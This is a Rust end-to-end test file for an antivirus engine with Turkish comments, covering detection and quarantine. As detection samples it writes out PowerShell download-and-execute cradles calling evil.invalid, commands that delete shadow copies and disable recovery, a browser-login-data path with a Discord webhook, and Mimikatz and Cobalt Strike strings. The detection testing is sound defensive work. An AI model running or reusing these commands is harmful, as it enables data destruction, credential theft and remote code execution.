use rand::RngCore;
use sha2::{Digest, Sha256};
use std::fs;
use std::path::Path;

use reko_av::engine::heuristic;
use reko_av::engine::signature::verify_signature;
use reko_av::infra::settings::HeuristicLevel;
use reko_av::models::{DetectionSource, ScanVerdict, ThreatEngine};
use reko_av::protection::behavior::{audit_startup_items, inspect_command_line};
use reko_av::protection::network::enumerate_tcp_ipv4_connections;
use reko_av::service::RekoService;

#[test]
fn end_to_end_detection_and_quarantine() {
    let svc = RekoService::new();

    // 1) CVD header imza sayısı
    let db = svc.db_updater.inspect_database();
    assert!(
        db.has_database() && db.total_signatures > 3_000_000,
        "Beklenen ClamAV veritabanı eksik: {} imza",
        db.total_signatures
    );
    println!("[PASS] ClamAV CVD: {} imza", db.total_signatures);

    // 2) clamd.exe başlatma ve canlı EICAR zINSTREAM taraması
    assert!(svc.clam.ensure_started(), "clamd.exe başlatılamadı: {}", svc.clam.status().message);
    let eicar = format!(
        "{}{}",
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$",
        "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    );
    let eicar_bytes = eicar.as_bytes();
    let clam_hit = svc.clam.scan_bytes(eicar_bytes);
    assert!(
        clam_hit.as_ref().is_some_and(|t| t.name.to_ascii_lowercase().contains("eicar")),
        "clamd zINSTREAM EICAR yakalamadı"
    );
    println!("[PASS] clamd zINSTREAM EICAR: {}", clam_hit.unwrap().name);

    // 3) SHA-256 hash motoru
    let eicar_hash = hex::encode(Sha256::digest(eicar_bytes));
    assert!(svc.rules.check_hash(&eicar_hash).is_some());
    println!("[PASS] Hash motoru EICAR: {}", &eicar_hash[..16]);

    // Türkçe karakterli geçici test dizini
    let root = std::env::temp_dir().join(format!(
        "RekoAV_RustTest_Şğüöçİ_{}",
        chrono::Local::now().timestamp_millis()
    ));
    fs::create_dir_all(&root).unwrap();

    // 4) RekoAV Kural Motoru testleri
    let ps_path = root.join("dropper_test.ps1");
    fs::write(
        &ps_path,
        "$wc = New-Object Net.WebClient; Invoke-Expression ($wc.DownloadString('http://evil.invalid/p.ps1'))",
    )
    .unwrap();
    let r_ps = svc.scanner.scan_file(&ps_path, true);
    assert!(r_ps.is_threat(), "PowerShell DownloadCradle tespit edilmedi");
    println!("[PASS] Kural: {}", r_ps.threat.unwrap().name);

    let ransom_path = root.join("wiper_test.bat");
    fs::write(
        &ransom_path,
        "@echo off\r\nvssadmin delete shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled no\r\n",
    )
    .unwrap();
    let r_ransom = svc.scanner.scan_file(&ransom_path, true);
    assert!(r_ransom.is_threat(), "Ransomware ShadowCopyWiper tespit edilmedi");
    println!("[PASS] Kural: {}", r_ransom.threat.unwrap().name);

    let stealer_path = root.join("stealer_test.py");
    fs::write(
        &stealer_path,
        "p = r'User Data\\Default\\Login Data'\nu = 'https://discord.com/api/webhooks/1234/fake'\n",
    )
    .unwrap();
    let r_stealer = svc.scanner.scan_file(&stealer_path, true);
    assert!(r_stealer.is_threat(), "InfoStealer tespit edilmedi");
    println!("[PASS] Kural: {}", r_stealer.threat.unwrap().name);

    // 5) Sezgisel PE32 Analizi (çift uzantı + UPX0 RWX + yüksek entropi + Process Injection API)
    let fake_pe = root.join("fatura.pdf.exe");
    let pe_bytes = build_suspicious_synthetic_pe();
    let (h_threat, h_score) =
        heuristic::analyze(&fake_pe, &pe_bytes, pe_bytes.len() as u64, HeuristicLevel::Medium);
    assert!(
        h_threat
            .as_ref()
            .is_some_and(|t| t.engine == ThreatEngine::Heuristic),
        "Sezgisel PE tespiti başarısız: {:?} (skor={h_score})",
        h_threat
    );
    println!(
        "[PASS] Sezgisel PE: {} (skor={})",
        h_threat.unwrap().name,
        h_score
    );

    // 6) Yanlış pozitif testi: Windows Katalog imzalı notepad.exe + temiz metin dosyası
    let notepad = Path::new(r"C:\Windows\System32\notepad.exe");
    if notepad.exists() {
        let sig = verify_signature(notepad);
        let r_np = svc.scanner.scan_file(notepad, true);
        assert_eq!(r_np.verdict, ScanVerdict::Clean, "notepad.exe yanlış pozitif verdi!");
        assert!(sig.is_valid && sig.is_trusted_vendor, "notepad.exe katalog imzası doğrulanamadı: {:?}", sig);
        println!("[PASS] notepad.exe temiz & katalog imzalı ({:?})", sig.publisher);
    }

    let clean_txt = root.join("normal_not.txt");
    fs::write(&clean_txt, "Merhaba bu tamamen temiz normal bir metin dosyasidir.").unwrap();
    let r_clean = svc.scanner.scan_file(&clean_txt, true);
    assert_eq!(r_clean.verdict, ScanVerdict::Clean);
    println!("[PASS] Temiz metin dosyası: Clean");

    // 7) AES-256-GCM Karantina Şifreleme -> Orijinal Silme -> Birebir SHA-256 Geri Yükleme
    let q_target = root.join("quarantine_me.bat");
    let q_payload = b"@echo off\r\nvssadmin delete shadows /all /quiet\r\nwmic shadowcopy delete\r\n";
    fs::write(&q_target, q_payload).unwrap();
    let orig_hash = hex::encode(Sha256::digest(q_payload));
    let q_scan = svc.scanner.scan_file(&q_target, true);
    assert!(q_scan.is_threat());

    let q_item = svc
        .quarantine
        .quarantine_file(&q_scan, DetectionSource::OnDemandScan)
        .expect("Karantina başarısız");
    assert!(!q_target.exists(), "Orijinal dosya karantina sonrası silinmemiş");
    let vault_bytes = fs::read(&q_item.vault_file).unwrap();
    assert_eq!(&vault_bytes[..4], b"RQV2", "RQV2 AES-256-GCM başlığı eksik");
    assert!(
        !String::from_utf8_lossy(&vault_bytes).contains("vssadmin"),
        "Karantina dosyası şifrelenmemiş!"
    );
    println!("[PASS] AES-256-GCM Karantina: şifreli & etkisiz");

    let restored_path = svc.quarantine.restore(&q_item.id, false).expect("Geri yükleme başarısız");
    let restored_bytes = fs::read(&restored_path).unwrap();
    assert_eq!(hex::encode(Sha256::digest(&restored_bytes)), orig_hash);
    println!("[PASS] Karantinadan birebir SHA-256 geri yükleme");

    // 8) Davranış komut satırı kuralları (Base64 EncodedCommand çözerek gerçek/yanlış-pozitif ayrımı)
    assert!(inspect_command_line("vssadmin.exe delete shadows /all /quiet").is_some());
    assert!(inspect_command_line("powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://x.invalid/a')\"").is_some());
    assert!(inspect_command_line(r"notepad.exe C:\Users\test\notes.txt").is_none());

    // Temiz Base64 EncodedCommand (ör. geliştirici python çalıştırıcı) -> yanlış pozitif OLMAMALI
    let benign_b64 = encode_utf16le_b64("& 'C:\\Users\\test\\Python312\\python.exe' 'helper.py' --mode check");
    assert!(
        inspect_command_line(&format!("powershell.exe -NoProfile -NonInteractive -EncodedCommand {benign_b64}")).is_none(),
        "Temiz EncodedCommand yanlış pozitif verdi!"
    );

    // Zararlı Base64 EncodedCommand (gizlenmiş IEX DownloadString) -> YAKALANMALI
    let evil_b64 = encode_utf16le_b64("IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid/rat.ps1')");
    assert!(
        inspect_command_line(&format!("powershell.exe -NoProfile -EncodedCommand {evil_b64}")).is_some(),
        "Base64 gizli zararlı EncodedCommand yakalanmadı!"
    );
    println!("[PASS] Davranış komut motoru (Base64 çözme + yanlış-pozitif koruması dahil)");

    // 9) Başlangıç denetimi
    let startup = audit_startup_items();
    println!("[PASS] Başlangıç denetimi: {} öğe", startup.len());

    // 10) YARA-X motoru (30 gömülü kural + Mimikatz / CobaltStrike tespiti + temiz dosya testi)
    assert!(
        svc.yara.rule_count() >= 30 && svc.yara.last_error().is_none(),
        "YARA-X kural derleme hatası: {:?} (count={})",
        svc.yara.last_error(),
        svc.yara.rule_count()
    );
    let yara_mimi = svc
        .yara
        .scan_bytes(b"gentilkiwi sekurlsa::logonpasswords privilege::debug");
    assert!(
        yara_mimi
            .as_ref()
            .is_some_and(|t| t.engine == ThreatEngine::YaraX && t.name.contains("Mimikatz")),
        "YARA-X Mimikatz yakalamadı: {:?}",
        yara_mimi
    );
    let yara_cs = svc
        .yara
        .scan_bytes(b"beacon.x64.dll ReflectiveLoader \\\\.\\pipe\\postex_1234");
    assert!(
        yara_cs
            .as_ref()
            .is_some_and(|t| t.engine == ThreatEngine::YaraX && t.name.contains("CobaltStrike")),
        "YARA-X CobaltStrike yakalamadı: {:?}",
        yara_cs
    );
    assert!(
        svc.yara
            .scan_bytes(b"Hello world, this is a completely clean text file.")
            .is_none(),
        "YARA-X temiz metinde yanlış pozitif verdi!"
    );
    println!(
        "[PASS] YARA-X motoru: {} kural aktif (Mimikatz + CobaltStrike yakalandı, temiz=Clean)",
        svc.yara.rule_count()
    );

    // 11) Native Win32 Ağ C2 Bağlantı Tarayıcı (GetExtendedTcpTable)
    let conns = enumerate_tcp_ipv4_connections();
    println!("[PASS] Ağ Kalkanı GetExtendedTcpTable: {} aktif dış TCP bağlantısı okundu", conns.len());

    // 12) Bulut Tehdit İstihbaratı (abuse.ch MalwareBazaar SHA-256 + Feodo C2 IP canlı HTTPS beslemesi)
    let (mb_cnt, c2_cnt) = svc.cloud.refresh_feeds(|_| {});
    let cstats = svc.cloud.stats();
    println!(
        "[PASS] Bulut İstihbaratı (abuse.ch): {} sıfır-gün SHA-256 | {} aktif C2 IP (yeni: {mb_cnt}/{c2_cnt})",
        cstats.malwarebazaar_hashes, cstats.feodo_c2_ips
    );

    let _ = fs::remove_dir_all(&root);
    svc.shutdown();
}

fn build_suspicious_synthetic_pe() -> Vec<u8> {
    let mut buf = vec![0u8; 16384];
    buf[0] = b'M';
    buf[1] = b'Z';
    let pe_off = 0x80usize;
    buf[0x3C..0x40].copy_from_slice(&(pe_off as u32).to_le_bytes());
    buf[pe_off..pe_off + 4].copy_from_slice(b"PE\0\0");
    buf[pe_off + 4..pe_off + 6].copy_from_slice(&0x014Cu16.to_le_bytes());
    buf[pe_off + 6..pe_off + 8].copy_from_slice(&1u16.to_le_bytes());
    buf[pe_off + 20..pe_off + 22].copy_from_slice(&0xE0u16.to_le_bytes());

    let opt = pe_off + 24;
    buf[opt..opt + 2].copy_from_slice(&0x010Bu16.to_le_bytes());
    buf[opt + 16..opt + 20].copy_from_slice(&0x1000u32.to_le_bytes());

    let sec = opt + 0xE0;
    buf[sec..sec + 8].copy_from_slice(b"UPX0\0\0\0\0");
    buf[sec + 8..sec + 12].copy_from_slice(&0x2000u32.to_le_bytes());
    buf[sec + 12..sec + 16].copy_from_slice(&0x1000u32.to_le_bytes());
    buf[sec + 16..sec + 20].copy_from_slice(&0x2000u32.to_le_bytes());
    buf[sec + 20..sec + 24].copy_from_slice(&0x400u32.to_le_bytes());
    buf[sec + 36..sec + 40].copy_from_slice(&0xE000_0020u32.to_le_bytes());

    rand::thread_rng().fill_bytes(&mut buf[0x400..0x400 + 8192]);
    let apis = b"VirtualAllocEx\0WriteProcessMemory\0CreateRemoteThread\0";
    buf[0x2800..0x2800 + apis.len()].copy_from_slice(apis);
    buf
}

fn encode_utf16le_b64(s: &str) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut raw = Vec::with_capacity(s.len() * 2);
    for u in s.encode_utf16() {
        raw.extend_from_slice(&u.to_le_bytes());
    }
    let mut out = String::with_capacity(raw.len() * 4 / 3 + 4);
    for chunk in raw.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = if chunk.len() > 1 { chunk[1] as u32 } else { 0 };
        let b2 = if chunk.len() > 2 { chunk[2] as u32 } else { 0 };
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(TABLE[((n >> 18) & 63) as usize] as char);
        out.push(TABLE[((n >> 12) & 63) as usize] as char);
        out.push(if chunk.len() > 1 { TABLE[((n >> 6) & 63) as usize] as char } else { '=' });
        out.push(if chunk.len() > 2 { TABLE[(n & 63) as usize] as char } else { '=' });
    }
    out
}
